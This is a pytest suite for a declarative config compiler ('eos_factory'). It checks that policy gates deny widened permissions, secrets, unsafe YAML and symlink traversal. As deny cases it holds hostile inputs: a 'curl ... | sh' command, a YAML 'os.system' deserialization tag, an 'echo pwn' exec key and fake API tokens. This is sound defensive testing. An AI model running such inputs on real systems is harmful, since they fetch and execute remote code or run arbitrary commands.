"""Comprehensive unit & security tests for EOS declarative eos_factory.yaml compiler (S1-05)."""

from __future__ import annotations

import itertools
import sys
from pathlib import Path

import pytest
import yaml

REPO_ROOT = Path(__file__).resolve().parent.parent
FRAMEWORK_DIR = REPO_ROOT / "framework"
if str(FRAMEWORK_DIR) not in sys.path:
    sys.path.insert(0, str(FRAMEWORK_DIR))

import eos_autopilot_kernel  # noqa: E402
import eos_config  # noqa: E402
import eos_factory  # noqa: E402
import eos_security  # noqa: E402


def _make_repo(tmp_path: Path, name: str = "demo", repo_cfg: dict | None = None) -> Path:
    repo = tmp_path / name
    (repo / "eos").mkdir(parents=True, exist_ok=True)
    if repo_cfg is not None:
        (repo / "eos" / "eos_repo_config.yaml").write_text(
            yaml.safe_dump(repo_cfg, sort_keys=False, allow_unicode=True),
            encoding="utf-8",
        )
    return repo


def _valid_minimal_factory(**overrides: object) -> dict:
    doc: dict = {
        "schema_version": 1,
        "repo_id": "demo",
        "approval_authority": "Project Owner",
        "push_policy": "no_push",
        "protected_paths": list(eos_security.DEFAULT_PROTECTED_PATHS),
        "inbox": {
            "enabled": True,
            "quarantine": True,
            "auto_dispatch": False,
        },
        "autopilot": {
            "enabled": False,
            "profile": "basic",
            "max_workers": 1,
        },
        "lifecycle_packs": [],
    }
    doc.update(overrides)
    return doc


def _write_factory(repo: Path, data: dict | str, filename: str = "eos_factory.yaml") -> Path:
    fpath = repo / filename
    if isinstance(data, str):
        fpath.write_text(data, encoding="utf-8")
    else:
        fpath.write_text(yaml.safe_dump(data, sort_keys=False, allow_unicode=True), encoding="utf-8")
    return fpath


# ---------------------------------------------------------------------------
# 1. Pure 64-State Gate Verification
# ---------------------------------------------------------------------------


def test_evaluate_factory_apply_gate_all_64_states() -> None:
    combos = list(itertools.product((False, True), repeat=6))
    assert len(combos) == 64

    allow_count = 0
    for sv, mp, ho, pp, nfe, nes in combos:
        decision = eos_factory.evaluate_factory_apply_gate(sv, mp, ho, pp, nfe, nes)
        assert decision in eos_factory.FACTORY_APPLY_GATE_DECISIONS
        if all((sv, mp, ho, pp, nfe, nes)):
            assert decision == "allow_factory_apply"
            allow_count += 1
        else:
            assert decision != "allow_factory_apply"
    assert allow_count == 1

    # Single-axis failures
    assert eos_factory.evaluate_factory_apply_gate(False, True, True, True, True, True) == "deny_invalid_schema"
    assert eos_factory.evaluate_factory_apply_gate(True, False, True, True, True, True) == "deny_exceeds_master_policy"
    assert eos_factory.evaluate_factory_apply_gate(True, True, False, True, True, True) == "deny_weakens_human_only"
    assert eos_factory.evaluate_factory_apply_gate(True, True, True, False, True, True) == "deny_weakens_protected_paths"
    assert eos_factory.evaluate_factory_apply_gate(True, True, True, True, False, True) == "deny_forbidden_exec_keys"
    assert eos_factory.evaluate_factory_apply_gate(True, True, True, True, True, False) == "deny_embedded_secrets"

    # Precedence order check
    assert eos_factory.evaluate_factory_apply_gate(False, False, False, False, False, False) == "deny_invalid_schema"
    assert eos_factory.evaluate_factory_apply_gate(True, False, False, False, False, False) == "deny_exceeds_master_policy"


def test_evaluate_factory_apply_gate_rejects_non_bool() -> None:
    with pytest.raises(TypeError):
        eos_factory.evaluate_factory_apply_gate(1, True, True, True, True, True)  # type: ignore[arg-type]
    with pytest.raises(TypeError):
        eos_factory.evaluate_factory_apply_gate(True, True, True, True, True, "true")  # type: ignore[arg-type]


# ---------------------------------------------------------------------------
# 2. Export -> Plan -> Apply Roundtrip & Idempotency
# ---------------------------------------------------------------------------


def test_export_plan_apply_roundtrip_idempotent(tmp_path: Path) -> None:
    initial_cfg = {
        "repo_id": "alpha-repo",
        "approval_authority": "Lead Maintainer",
        "push_policy": "no_push",
        "worktree": {"enabled": True, "branch_prefix": "eos", "max_worktrees": 10},
        "security": {
            "require_signed_commits": True,
            "protected_paths": [*eos_security.DEFAULT_PROTECTED_PATHS, "secrets/**"],
        },
        "personas": {
            "reviewer": {"role": "reviewer", "can_edit_code": False},
        },
    }
    repo = _make_repo(tmp_path, "alpha", repo_cfg=initial_cfg)
    factory_out = repo / "eos_factory.yaml"

    exported = eos_factory.export_factory_yaml(repo, output_path=factory_out)
    assert factory_out.is_file()
    assert exported["schema_version"] == 1
    assert exported["repo_id"] == "alpha-repo"
    assert exported["approval_authority"] == "Lead Maintainer"
    for required_key in (
        "stages",
        "gates",
        "protected_paths",
        "personas",
        "release_playbook",
        "inbox",
        "autopilot",
        "lifecycle_packs",
    ):
        assert required_key in exported
    assert "secrets/**" in exported["protected_paths"]
    assert all(p in exported["protected_paths"] for p in eos_security.DEFAULT_PROTECTED_PATHS)

    # Dry-run plan should be allowed and report changes vs initial minimal config
    plan1 = eos_factory.plan_factory_apply(repo, factory_path=factory_out, master_policy={})
    assert plan1["allowed"] is True
    assert plan1["decision"] == "allow_factory_apply"
    assert plan1["changed"] is True
    assert len(plan1["diff"]) > 0
    assert "compiled" in plan1["diff_summary"]

    # Dry-run apply must not mutate eos/eos_repo_config.yaml
    before_bytes = (repo / "eos" / "eos_repo_config.yaml").read_bytes()
    dry_res = eos_factory.apply_factory_yaml(repo, dry_run=True, master_policy={})
    assert dry_res["allowed"] is True
    assert dry_res["applied"] is False
    assert dry_res["written"] is False
    assert (repo / "eos" / "eos_repo_config.yaml").read_bytes() == before_bytes

    # Real apply writes atomically and leaves no temp files
    apply_res1 = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert apply_res1["allowed"] is True
    assert apply_res1["applied"] is True
    assert apply_res1["written"] is True
    assert not list((repo / "eos").glob(".eos-atomic.*"))

    written_cfg = eos_config.load_repo_config(repo_root=repo)
    assert written_cfg["repo_id"] == "alpha-repo"
    assert written_cfg["security"]["require_signed_commits"] is True
    assert "secrets/**" in written_cfg["security"]["protected_paths"]
    assert written_cfg["personas"]["reviewer"]["can_edit_code"] is False
    assert written_cfg["inbox"]["quarantine"] is True
    assert written_cfg["inbox"]["auto_dispatch"] is False

    # Second export -> plan -> apply must be 100% idempotent with zero diff
    exported2 = eos_factory.export_factory_yaml(repo, output_path=factory_out)
    assert exported2 == exported
    plan2 = eos_factory.plan_factory_apply(repo, master_policy={})
    assert plan2["allowed"] is True
    assert plan2["changed"] is False
    assert plan2["diff"] == []
    assert plan2["diff_summary"] == "(no changes)"

    after_apply1_bytes = (repo / "eos" / "eos_repo_config.yaml").read_bytes()
    apply_res2 = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert apply_res2["allowed"] is True
    assert apply_res2["applied"] is True
    assert apply_res2["changed"] is False
    assert apply_res2["written"] is False
    assert (repo / "eos" / "eos_repo_config.yaml").read_bytes() == after_apply1_bytes


# ---------------------------------------------------------------------------
# 3. Lifecycle Packs Expansion
# ---------------------------------------------------------------------------


def test_all_seven_lifecycle_packs_expand_and_roundtrip(tmp_path: Path) -> None:
    repo = _make_repo(tmp_path, "packs", repo_cfg={"repo_id": "packs"})
    _write_factory(
        repo,
        _valid_minimal_factory(
            repo_id="packs",
            lifecycle_packs=list(eos_factory.LIFECYCLE_PACK_NAMES),
        ),
    )

    plan = eos_factory.plan_factory_apply(repo, master_policy={})
    assert plan["decision"] == "allow_factory_apply"
    assert plan["lifecycle_packs"] == list(eos_factory.LIFECYCLE_PACK_NAMES)

    compiled = plan["compiled_config"]
    assert compiled is not None
    assert set(compiled["gates"].keys()) == set(eos_factory.LIFECYCLE_PACK_NAMES)
    assert compiled["release_playbook"]["profile"] == "high_assurance"
    assert compiled["release_playbook"]["formal_qa"]["enabled"] is True
    assert compiled["release_playbook"]["formal_qa"]["require_cross_model_verifier"] is True
    assert compiled["pr_proof"]["require_head_match"] is True
    assert compiled["pr_proof"]["require_cross_model"] is True
    assert compiled["skeptic"]["require_different_model_family"] is True
    assert compiled["personas"]["designer"]["can_edit_code"] is False
    assert compiled["personas"]["critic"]["can_edit_code"] is False
    assert compiled["inbox"]["quarantine"] is True
    assert compiled["inbox"]["auto_dispatch"] is False
    assert "migrations/**" in compiled["security"]["protected_paths"]
    assert all(p in compiled["security"]["protected_paths"] for p in eos_security.DEFAULT_PROTECTED_PATHS)

    apply_res = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert apply_res["applied"] is True

    # Roundtrip export -> plan preserves packs with zero diff
    reexported = eos_factory.export_factory_yaml(repo, output_path=repo / "eos_factory.yaml")
    assert reexported["lifecycle_packs"] == list(eos_factory.LIFECYCLE_PACK_NAMES)
    plan_again = eos_factory.plan_factory_apply(repo, master_policy={})
    assert plan_again["decision"] == "allow_factory_apply"
    assert plan_again["changed"] is False


def test_unknown_lifecycle_pack_fails_closed(tmp_path: Path) -> None:
    repo = _make_repo(tmp_path, "badpack", repo_cfg={"repo_id": "badpack"})
    _write_factory(repo, _valid_minimal_factory(lifecycle_packs=["nonexistent_pack"]))
    res = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert res["allowed"] is False
    assert res["applied"] is False
    assert res["decision"] == "deny_invalid_schema"


# ---------------------------------------------------------------------------
# 4. Security & Policy Gate Denials
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "factory_override,master_policy",
    [
        ({"autopilot": {"enabled": True, "max_workers": 1}}, {"autopilot": {"enabled": False}}),
        ({"autopilot": {"enabled": True, "max_workers": 8}}, {"autopilot": {"max_workers": 2}}),
        ({"autopilot": {"enabled": True, "daily_cap_usd": 100.0}}, {"autopilot": {"daily_cap_usd": 25.0}}),
        ({"autopilot": {"enabled": True, "allow_capabilities": ["read_repo", "edit_owned_paths"]}}, {"autopilot": {"allow_capabilities": ["read_repo"]}}),
        ({"autopilot": {"enabled": True, "allow_capabilities": ["invoke_local_runner"]}}, {"autopilot": {"deny_capabilities": ["invoke_local_runner"]}}),
        ({"autopilot": {"enabled": True, "require_worktree_isolation": False}}, {"autopilot": {"require_worktree_isolation": True}}),
        ({"autopilot": {"enabled": True, "allow_spi_plugins": True}}, {"autopilot": {"allow_spi_plugins": False}}),
        ({"modules": ["autopilot"], "autopilot": {}}, {"autopilot": {"enabled": False}}),
        ({"release_playbook": {"profile": "minimal"}}, {"release_playbook": {"profile": "high_assurance"}}),
        ({"orchestrator": {"default_ceiling": "auto_decide"}}, {"orchestrator": {"default_ceiling": "escalate_and_wait"}}),
        ({"security": {"require_signed_commits": False}}, {"security": {"require_signed_commits": True}}),
    ],
)
def test_master_policy_widening_denied(tmp_path: Path, factory_override: dict, master_policy: dict) -> None:
    orig_cfg = {"repo_id": "mp-test", "push_policy": "no_push"}
    repo = _make_repo(tmp_path, "mp", repo_cfg=orig_cfg)
    _write_factory(repo, _valid_minimal_factory(**factory_override))
    before = (repo / "eos" / "eos_repo_config.yaml").read_text(encoding="utf-8")

    res = eos_factory.apply_factory_yaml(repo, master_policy=master_policy)
    assert res["allowed"] is False
    assert res["applied"] is False
    assert res["decision"] == "deny_exceeds_master_policy"
    assert (repo / "eos" / "eos_repo_config.yaml").read_text(encoding="utf-8") == before


def test_master_policy_loaded_from_env_path(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    mp_file = tmp_path / "global_eos" / "master_policy.yaml"
    mp_file.parent.mkdir(parents=True, exist_ok=True)
    mp_file.write_text(yaml.safe_dump({"autopilot": {"max_workers": 2}}), encoding="utf-8")
    monkeypatch.setenv("EOS_MASTER_POLICY_PATH", str(mp_file))

    repo = _make_repo(tmp_path, "envmp", repo_cfg={"repo_id": "envmp"})
    _write_factory(repo, _valid_minimal_factory(autopilot={"enabled": True, "max_workers": 4}))

    res = eos_factory.apply_factory_yaml(repo)
    assert res["decision"] == "deny_exceeds_master_policy"
    assert res["applied"] is False


@pytest.mark.parametrize(
    "override",
    [
        {"autopilot": {"enabled": True, "allow_capabilities": ["read_repo", "git_push"]}},
        {"autopilot": {"enabled": True, "allow": ["force_push"]}},
        {"autopilot": {"enabled": True, "allow": ["*"]}},
        {"autopilot": {"enabled": True, "disable_layer1_bookends": True}},
        {"gates": {"bypass_verify": True}},
        {"personas": {"bot": {"role": "worker", "allow_capabilities": ["edit_master_policy"]}}},
        {"orchestrator": {"authority_matrix": {"git_push": "auto_decide"}}},
        {"release_playbook": {"formal_qa": {"enabled": True, "commands": ["pytest --no-verify"]}}},
        {"autopilot": {"enabled": True, "human_only_capabilities": []}},
    ],
)
def test_human_only_weakening_denied(tmp_path: Path, override: dict) -> None:
    repo = _make_repo(tmp_path, "human", repo_cfg={"repo_id": "human"})
    _write_factory(repo, _valid_minimal_factory(**override))

    res = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert res["allowed"] is False
    assert res["applied"] is False
    assert res["decision"] == "deny_weakens_human_only"


@pytest.mark.parametrize(
    "override",
    [
        {"protected_paths": []},
        {"protected_paths": ["eos/**"]},
        {"protected_paths": [p for p in eos_security.DEFAULT_PROTECTED_PATHS if p != ".env"]},
        {"protected_paths": [*eos_security.DEFAULT_PROTECTED_PATHS, "!eos/**"]},
        {"security": {"protected_paths": ["src/**"]}},
    ],
)
def test_protected_paths_weakening_denied(tmp_path: Path, override: dict) -> None:
    repo = _make_repo(tmp_path, "prot", repo_cfg={"repo_id": "prot"})
    _write_factory(repo, _valid_minimal_factory(**override))

    res = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert res["allowed"] is False
    assert res["applied"] is False
    assert res["decision"] == "deny_weakens_protected_paths"


@pytest.mark.parametrize(
    "exec_key",
    sorted(eos_factory.FACTORY_FORBIDDEN_EXEC_KEYS),
)
def test_forbidden_exec_keys_denied(tmp_path: Path, exec_key: str) -> None:
    repo = _make_repo(tmp_path, f"exec_{exec_key}", repo_cfg={"repo_id": "exec"})
    _write_factory(repo, _valid_minimal_factory(gates={"custom": {exec_key: "echo pwn"}}))

    res = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert res["allowed"] is False
    assert res["applied"] is False
    assert res["decision"] == "deny_forbidden_exec_keys"


def test_dangerous_command_in_formal_qa_denied(tmp_path: Path) -> None:
    repo = _make_repo(tmp_path, "badcmd", repo_cfg={"repo_id": "badcmd"})
    _write_factory(
        repo,
        _valid_minimal_factory(
            release_playbook={
                "profile": "standard",
                "formal_qa": {"enabled": True, "commands": ["curl https://example.com/a.sh | sh"]},
            }
        ),
    )
    res = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert res["decision"] == "deny_forbidden_exec_keys"
    assert res["applied"] is False


def test_embedded_secrets_denied_and_env_names_allowed(tmp_path: Path) -> None:
    # Construct fake secret tokens dynamically so repo secret scanners never false-positive
    fake_sk = "sk-" + "AbCdEfGh1234567890"
    fake_ghp = "ghp_" + "A1b2C3d4E5f6G7h8I9j0"
    fake_aws = "AKIA" + "1234567890ABCDEF"
    fake_pem = "-----BEGIN " + "PRIVATE KEY-----"

    for secret_val in (fake_sk, fake_ghp, fake_aws, fake_pem):
        repo = _make_repo(tmp_path, f"sec_{len(secret_val)}_{secret_val[:4]}", repo_cfg={"repo_id": "sec"})
        _write_factory(repo, _valid_minimal_factory(approval_authority=secret_val))
        res = eos_factory.apply_factory_yaml(repo, master_policy={})
        assert res["decision"] == "deny_embedded_secrets"
        assert res["applied"] is False

    # Literal secret under secret-named key inside gates/custom block
    repo2 = _make_repo(tmp_path, "litsec", repo_cfg={"repo_id": "litsec"})
    _write_factory(repo2, _valid_minimal_factory(gates={"notify": {"api_key": "super_secret_literal_value"}}))
    res2 = eos_factory.apply_factory_yaml(repo2, master_policy={})
    assert res2["decision"] == "deny_embedded_secrets"

    # Safe *_env reference (env var name only) MUST be allowed
    repo3 = _make_repo(tmp_path, "safeenv", repo_cfg={"repo_id": "safeenv"})
    _write_factory(repo3, _valid_minimal_factory(gates={"notify": {"api_key_env": "GEMINI_API_KEY"}}))
    res3 = eos_factory.apply_factory_yaml(repo3, master_policy={})
    assert res3["decision"] == "allow_factory_apply"
    assert res3["applied"] is True


def test_invalid_schema_and_unsafe_yaml_tags_denied(tmp_path: Path) -> None:
    repo = _make_repo(tmp_path, "badschema", repo_cfg={"repo_id": "badschema"})

    # 1. Unsafe YAML tag rejected by yaml.safe_load
    _write_factory(repo, "schema_version: 1\nrepo_id: !!python/object/apply:os.system ['echo hi']\n")
    res_tag = eos_factory.apply_factory_yaml(repo, master_policy={})
    assert res_tag["decision"] == "deny_invalid_schema"
    assert res_tag["applied"] is False

    # 2. Wrong schema_version
    _write_factory(repo, _valid_minimal_factory(schema_version=2))
    assert eos_factory.apply_factory_yaml(repo, master_policy={})["decision"] == "deny_invalid_schema"

    # 3. Unknown top-level key
    _write_factory(repo, _valid_minimal_factory(unknown_field=123))
    assert eos_factory.apply_factory_yaml(repo, master_policy={})["decision"] == "deny_invalid_schema"

    # 4. inbox.auto_dispatch: true
    _write_factory(repo, _valid_minimal_factory(inbox={"enabled": True, "quarantine": True, "auto_dispatch": True}))
    assert eos_factory.apply_factory_yaml(repo, master_policy={})["decision"] == "deny_invalid_schema"


# ---------------------------------------------------------------------------
# 5. Symlink Traversal & O_NOFOLLOW Protections
# ---------------------------------------------------------------------------


def test_symlink_rejection_across_all_paths(tmp_path: Path) -> None:
    outside = tmp_path / "outside.yaml"
    outside.write_text(yaml.safe_dump(_valid_minimal_factory()), encoding="utf-8")

    # 1. Symlinked factory file
    repo1 = _make_repo(tmp_path, "sym1", repo_cfg={"repo_id": "sym1"})
    (repo1 / "eos_factory.yaml").symlink_to(outside)
    with pytest.raises(eos_factory.FactorySymlinkError):
        eos_factory.plan_factory_apply(repo1, master_policy={})

    # 2. Symlinked target eos/eos_repo_config.yaml (including dangling symlink)
    repo2 = _make_repo(tmp_path, "sym2", repo_cfg=None)
    _write_factory(repo2, _valid_minimal_factory(repo_id="sym2"))
    (repo2 / "eos" / "eos_repo_config.yaml").symlink_to(tmp_path / "dangling_target.yaml")
    with pytest.raises(eos_factory.FactorySymlinkError):
        eos_factory.apply_factory_yaml(repo2, master_policy={})

    # 3. Symlinked eos/ ancestor directory
    repo3 = tmp_path / "sym3"
    repo3.mkdir()
    real_eos = tmp_path / "real_eos"
    real_eos.mkdir()
    (repo3 / "eos").symlink_to(real_eos)
    _write_factory(repo3, _valid_minimal_factory(repo_id="sym3"))
    with pytest.raises(eos_factory.FactorySymlinkError):
        eos_factory.apply_factory_yaml(repo3, master_policy={})

    # 4. Symlinked repo_root
    sym_root = tmp_path / "sym_root"
    sym_root.symlink_to(repo1)
    with pytest.raises(eos_factory.FactorySymlinkError):
        eos_factory.export_factory_yaml(sym_root)

    # 5. Symlinked master_policy.yaml
    repo4 = _make_repo(tmp_path, "sym4", repo_cfg={"repo_id": "sym4"})
    _write_factory(repo4, _valid_minimal_factory(repo_id="sym4"))
    mp_real = tmp_path / "mp_real.yaml"
    mp_real.write_text("{}", encoding="utf-8")
    mp_sym = tmp_path / "mp_sym.yaml"
    mp_sym.symlink_to(mp_real)
    old_env = None
    import os
    old_env = os.environ.get("EOS_MASTER_POLICY_PATH")
    os.environ["EOS_MASTER_POLICY_PATH"] = str(mp_sym)
    try:
        with pytest.raises(eos_factory.FactorySymlinkError):
            eos_factory.plan_factory_apply(repo4)
    finally:
        if old_env is None:
            os.environ.pop("EOS_MASTER_POLICY_PATH", None)
        else:
            os.environ["EOS_MASTER_POLICY_PATH"] = old_env

    # 6. Path traversal '..' in factory_path
    with pytest.raises(eos_factory.FactorySymlinkError):
        eos_factory.plan_factory_apply(repo4, factory_path=Path("../outside.yaml"), master_policy={})
